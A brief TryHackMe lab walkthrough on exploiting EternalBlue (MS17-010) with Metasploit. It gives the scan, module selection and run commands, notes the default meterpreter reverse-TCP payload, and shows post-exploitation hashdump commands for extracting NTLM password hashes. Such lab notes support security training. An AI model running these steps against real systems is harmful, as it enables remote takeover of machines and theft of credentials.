# EternalBlue (MS17-010) + Metasploit Basics

**Platform:** TryHackMe · **Vuln:** SMBv1 RCE (MS17-010), plus vsftpd backdoor

## Flow
```
db_nmap -sV TARGET-IP        # populates the MSF database (auto-fills RHOSTS + arch)
search eternalblue type:exploit
use 0
set RHOSTS TARGET-IP
show options
run                           # LHOST auto-set to AttackBox; payload auto = windows/x64/meterpreter/reverse_tcp
```
Default settings here: `LPORT 4444`, `RPORT 445`. Works "automatically" because
the prior `db_nmap` scan told MSF the target is Windows x64.

## Module types (`type:` filter)
- `exploit` — attacks a vuln for access
- `auxiliary` — scan / enum / brute / DoS / sniff (not an exploit)
- `payload` — runs after a successful exploit (reverse shells, meterpreter)
- `post` — post-exploitation (privesc, cred dump, pivot)
- `encoder` — obfuscate payloads (AV/IDS evasion)
- `nop` — NOP-sled generators (used in **buffer overflow** exploits)

## Post-exploitation
```
hashdump            # format is LM:NTLM  -> answer is the NTLM part (after the colon)
run post/windows/gather/hashdump    # more stable variant
```
Flag: `C:\Users\Administrator\Desktop\flag.txt`. `/dev/null` discards stderr noise.

---

<div align="center">

**Author | Gresa Hisa**

</div>
